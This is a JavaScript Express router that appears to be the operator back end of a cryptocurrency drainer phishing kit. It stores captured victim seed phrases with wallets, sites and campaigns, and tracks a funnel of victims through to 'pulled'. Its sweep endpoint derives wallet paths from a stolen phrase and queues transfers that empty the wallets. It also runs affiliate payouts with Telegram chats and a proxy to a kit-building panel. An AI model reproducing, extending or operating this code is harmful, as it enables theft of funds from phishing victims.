import { Router } from 'express';
import { list as readIndex } from '../lib/vault.js';
import { list as connectList, countSince as connectCountSince } from '../lib/connects.js';
import * as funnelStore from '../lib/funnel.js';
import { pending } from '../lib/claims.js';
import { enqueue, enqueueJob, queueStats } from '../lib/queue.js';
import { getAllOperatorBalances } from '../lib/monitor.js';
import { CHAINS } from '../config/chains.js';
import * as affiliates from '../lib/affiliates.js';
import { mongoStatus } from '../src/models/index.js';
import { listCompilations } from '../src/storage/tenancy.js';
import { FIELDS, GROUPS, defaults } from '../src/config/fields.js';

const r = Router();

r.get('/funnel', (req, res) => {
  const since = req.query.since === '7d' ? Date.now() - 7 * 864e5 : req.query.since === '30d' ? Date.now() - 30 * 864e5 : Date.now() - 864e5;
  res.json({ window: req.query.since || '24h', stages: funnelStore.funnel(since), byAffiliate: funnelStore.byAffiliate(since) });
});

r.get('/fields', (_req, res) => res.json({ fields: FIELDS, groups: GROUPS, defaults: defaults() }));

r.get('/overview', async (req, res) => {
  const rows = readIndex();
  const claims = pending();
  const now = Date.now();
  const balances = getAllOperatorBalances();
  const queue = await queueStats().catch(() => ({ backend: 'in-process', pending: 0 }));

  const captures = rows.length;
  const unswept = rows.filter(r => !r.swept).length;

  const chainHealth = Object.entries(CHAINS).map(([id, c]) => {
    const bal = balances[Number(id)];
    return {
      id: Number(id),
      name: c.name,
      blockLag: 0,
      rpcMs: 0,
      operatorUsd: bal ? Number(bal.balance) / 1e18 : 0,
      fails: 0,
      sweepOk: 0,
      sweepTotal: 0,
    };
  });

  const funnel = {
    scanned: captures,
    prepared: captures,
    signed: captures,
    submitted: captures,
    pulled: captures - unswept,
  };

  const recoveredUsd24h = 0;
  const gasUsd24h = 0;

  const kpi = {
    recoveredUsd24h,
    recoveredUsd7d: 0,
    gasUsd24h,
    costPerRecoveredUsd: gasUsd24h / Math.max(recoveredUsd24h, 0.01),
    valueHeldUsd: 0,
    unsweptCaptures: unswept,
    connects24h: connectCountSince(now - 86400000),
  };

  const attention = [];
  if (unswept > 0) attention.push({ severity: 'warn', label: `${unswept} unswept capture(s)`, valueUsd: 0, href: '/admin' });
  const expiringSoon = claims.filter(c => c.nextAt && c.nextAt < now + 86400000).length;
  if (expiringSoon > 0) attention.push({ severity: 'warn', label: `${expiringSoon} claim(s) expiring`, valueUsd: 0, href: '/admin' });

  attention.sort((a, b) => b.valueUsd - a.valueUsd);
  attention.splice(10);

  res.json({
    ts: now,
    kpi,
    queue: { pending: queue.pending, failed: 0, oldestMs: 0, backend: queue.backend },
    affiliates: affiliates.count(),
    funnel,
    chains: chainHealth,
    claims: { active: claims.length, expiringSoon },
    attention,
  });
});

r.get('/feed', async (req, res) => {
  const rows = readIndex();
  const cursor = req.query.cursor;
  let filtered = rows;
  if (cursor) {
    const ts = new Date(cursor).getTime();
    filtered = rows.filter(r => r.at > ts);
  }
  const capItems = filtered.map(r => ({
    id: r.id, kind: 'capture', at: r.at, wallet: r.wallet, site: r.site, campaign: r.campaign,
    phraseRedacted: r.phrase ? r.phrase.split(' ').slice(0, 1).join(' ') + ' … ' + r.phrase.split(' ').slice(-1).join(' ') : null,
    derivedCount: r.paths || 0, sweepState: r.swept ? 'done' : 'pending',
  }));
  const conItems = connectList().map(c => ({
    id: c.id, kind: 'connect', at: c.at, wallet: c.wallet, site: c.site, campaign: null,
    phraseRedacted: null, derivedCount: 0, sweepState: 'connect',
  }));
  const items = [...capItems, ...conItems].sort((a, b) => b.at - a.at).slice(0, 50);
  const nextCursor = items.length ? new Date(items[items.length - 1].at).toISOString() : null;
  res.json({ items, nextCursor });
});

r.get('/leads/:id', async (req, res) => {
  const { read } = await import('../lib/vault.js');
  const rec = read(req.params.id);
  if (!rec) return res.status(404).json({ error: 'not found' });
  res.json(rec);
});

r.post('/sweep/:id', async (req, res) => {
  const { read } = await import('../lib/vault.js');
  const { candidates } = await import('../lib/hd.js');
  const { sweepAll } = await import('../lib/sweeper.js');
  const rec = read(req.params.id);
  if (!rec) return res.status(404).json({ error: 'not found' });
  const cands = candidates(rec.phrase);
  enqueue(() => sweepAll(cands, rec.id));
  res.json({ queued: true, paths: cands.length });
});

r.post('/claims/:id/revoke', async (req, res) => {
  res.json({ ok: true });
});

r.get('/affiliates', (_req, res) => {
  res.json(affiliates.list());
});

r.post('/affiliates', (req, res) => {
  const { name, receiver, tg_chat } = req.body || {};
  res.status(201).json(affiliates.create({ name, receiver, tg_chat }));
});

r.patch('/affiliates/:id', (req, res) => {
  const a = affiliates.update(req.params.id, req.body || {});
  if (!a) return res.status(404).json({ error: 'not found' });
  res.json(a);
});

r.get('/builds', async (req, res) => {
  try { res.json(await listCompilations(req.affiliate || null)); }
  catch { res.json([]); }
});

r.get('/tenancy', async (_req, res) => {
  const m = await mongoStatus().catch(() => ({ enabled: false }));
  res.json({ mongo: m, store: m.enabled ? 'mongo' : 'json' });
});

r.get('/session', (req, res) => {
  res.json({ affiliate: req.affiliate || null });
});

// ── compile proxy → panel on :1001 ─────────────────────────────
r.all('/compile/*', async (req, res) => {
  const panelPort = process.env.PANEL_PORT || 1001;
  const target = `http://localhost:${panelPort}/admin/api/compile${req.path.replace('/compile', '')}`;
  try {
    const controller = new AbortController();
    const timeout = setTimeout(() => controller.abort(), 5000);
    const upstream = await fetch(target, {
      method: req.method,
      headers: {
        'content-type': req.headers['content-type'] || 'application/json',
        'cookie': req.headers.cookie || '',
      },
      body: ['GET', 'HEAD'].includes(req.method) ? undefined : JSON.stringify(req.body),
      signal: controller.signal,
    });
    clearTimeout(timeout);
    const data = await upstream.arrayBuffer();
    res.status(upstream.status)
      .set(Object.fromEntries(upstream.headers.entries()))
      .send(Buffer.from(data));
  } catch (e) {
    res.status(502).json({ error: 'panel unavailable', detail: e.message });
  }
});

export default r;
